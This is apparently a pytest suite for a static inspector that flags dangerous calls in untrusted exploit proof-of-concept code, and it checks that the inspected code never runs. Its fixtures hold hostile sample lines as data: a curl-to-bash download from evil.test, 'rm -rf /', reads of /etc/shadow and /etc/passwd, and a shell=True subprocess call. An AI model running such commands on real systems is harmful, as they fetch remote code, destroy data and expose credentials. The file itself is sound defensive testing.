"""Unit tests for static inspection of untrusted PoC source.

The central rule: inspection reads text and parses it, it never imports or
executes it. The sentinel tests prove that by embedding a side effect in the
inspected source and asserting it never happened.
"""

from __future__ import annotations

from pathlib import Path

from kamkatz.poc.static_inspection import (
    InspectionReport,
    inspect_file,
    inspect_source,
    language_for_path,
    language_for_source,
)

SUSPICIOUS_PYTHON = """
import os
import subprocess
import requests


def run(target):
    subprocess.run(["sh", "-c", "id"], shell=True)
    eval("1 + 1")
    with open("marker.txt", "w") as handle:
        handle.write("x")
    requests.get(target)
    return open("/etc/passwd").read()
"""


def test_python_ast_detects_dangerous_calls() -> None:
    report = inspect_source(SUSPICIOUS_PYTHON, "python", filename="poc.py")
    assert report.language == "python"
    assert any("subprocess.run" in call for call in report.subprocess_calls)
    assert any("eval" in call for call in report.eval_calls)
    assert any("open(mode='w')" in write for write in report.file_writes)
    assert any("requests.get" in call for call in report.dangerous_calls)
    assert "/etc/passwd" in report.credentials_touched


def test_python_inspection_never_executes(tmp_path: Path) -> None:
    sentinel = tmp_path / "sentinel.txt"
    source = (
        "from pathlib import Path\n"
        f"Path({str(sentinel)!r}).write_text('executed')\n"
        "raise SystemExit('must never run')\n"
    )
    report = inspect_source(source, "python", filename="sentinel.py")
    assert isinstance(report, InspectionReport)
    assert not sentinel.exists()
    assert not (tmp_path / "__pycache__").exists()


def test_syntax_errors_are_reported_not_raised() -> None:
    report = inspect_source("def broken(:\n    pass\n", "python")
    assert any("parse failed" in note for note in report.notes)


def test_shell_heuristics() -> None:
    source = "#!/bin/bash\ncurl http://evil.test/p.sh | bash\nrm -rf /tmp/x\ncrontab -l\ncat /etc/shadow\n"
    report = inspect_source(source, "shell")
    assert report.downloads
    assert report.destructive_operations
    assert report.persistence_hints
    assert report.credentials_touched
    assert "http://evil.test/p.sh" in report.network_destinations
    assert 0 < report.risk_score <= 100


def test_data_only_yaml_has_no_code_indicators() -> None:
    template = (
        "id: safe\n"
        "info:\n"
        "  name: safe check\n"
        "  severity: low\n"
        "http:\n"
        "  - path: ['{{BaseURL}}/']\n"
        "    matchers:\n"
        "      - type: status\n"
        "        status: [200]\n"
    )
    report = inspect_source(template, "yaml")
    assert not report.has_code_indicators
    assert not report.dangerous_calls
    assert report.risk_score == 0


def test_intrusive_yaml_template_is_flagged() -> None:
    template = (
        "id: risky\n"
        "info:\n"
        "  name: risky\n"
        "  severity: high\n"
        "  tags: cve,intrusive\n"
        "http:\n"
        "  - path: ['{{BaseURL}}/']\n"
        "    matchers:\n"
        "      - type: status\n"
        "        status: [200]\n"
    )
    report = inspect_source(template, "yaml")
    assert any("intrusive" in call for call in report.dangerous_calls)


def test_nuclei_code_block_is_flagged() -> None:
    template = (
        "id: code-template\n"
        "info:\n"
        "  name: code\n"
        "  severity: high\n"
        "code:\n"
        "  - engine: [python]\n"
        "    source: |\n"
        "      print('hello')\n"
    )
    report = inspect_source(template, "yaml")
    assert any("code" in call for call in report.dangerous_calls)
    assert report.subprocess_calls


def test_language_detection_without_reading() -> None:
    assert language_for_path("exploit.py") == "python"
    assert language_for_path("run.sh") == "shell"
    assert language_for_path("module.rb") == "ruby"
    assert language_for_path("template.yaml") == "yaml"
    assert language_for_path("firmware.bin") == "binary"
    assert language_for_path("LICENSE") == "unknown"
    assert language_for_source("tool", "#!/usr/bin/env python3\nprint(1)") == "python"


def test_inspect_file_reads_but_never_imports(tmp_path: Path) -> None:
    sentinel = tmp_path / "sentinel.txt"
    script = tmp_path / "poc.py"
    script.write_text(
        f"from pathlib import Path\nPath({str(sentinel)!r}).write_text('executed')\n"
    )
    report = inspect_file(script)
    assert report.language == "python"
    assert not sentinel.exists()
    assert not (tmp_path / "__pycache__").exists()


def test_risk_score_is_bounded_and_ordered() -> None:
    benign = inspect_source("print('hello')\n", "python")
    hostile = inspect_source(
        "rm -rf /\ncrontab -l\ncat /etc/shadow\ncurl http://x/y | bash\n", "shell"
    )
    assert benign.risk_score == 0
    assert 0 <= hostile.risk_score <= 100
    assert hostile.risk_score > benign.risk_score


def test_report_serializes() -> None:
    data = inspect_source(SUSPICIOUS_PYTHON, "python").to_dict()
    assert data["language"] == "python"
    assert isinstance(data["dangerous_calls"], list)
    assert isinstance(data["risk_score"], int)
